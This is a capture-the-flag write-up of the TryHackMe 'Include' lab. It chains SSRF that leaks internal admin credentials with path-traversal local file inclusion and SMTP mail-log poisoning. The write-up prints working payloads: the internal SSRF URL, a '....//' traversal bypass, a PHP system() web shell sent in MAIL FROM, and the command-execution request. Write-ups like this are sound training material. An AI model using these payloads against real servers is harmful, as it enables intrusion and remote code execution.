# SSRF + LFI Log Poisoning — "Include"

**Platform:** TryHackMe (Include) · **Vuln:** SSRF → internal creds, then LFI + log poisoning → RCE

## Flag 1 — SSRF
"Banner Image URL" field is SSRF-able. Intercept the POST in Burp, set:
```
url=http://127.0.0.1:5000/getAllAdmins101099991
```
Returns base64 JSON creds for the internal SysMon app → decode → `administrator:PASS`.
Key point: the **server** must fetch the internal URL — browsing to it directly fails.
(Watch the port: 5000, not 50000.)

## Flag 2 — LFI + SMTP log poisoning
`profile.php?img=` is path-traversable with the `....//` bypass:
```
profile.php?img=....//....//....//....//....//....//....//....//....//var/log/mail.log
```
Inject PHP into the mail log via SMTP (port 25):
```
MAIL FROM: <?php system($_GET['cmd']); ?>
```
Then RCE through the LFI:
```
profile.php?img=..(traversal)../var/log/mail.log&cmd=ls /var/www/html
```
→ find the hidden flag file.

---

<div align="center">

**Author | Gresa Hisa**

</div>
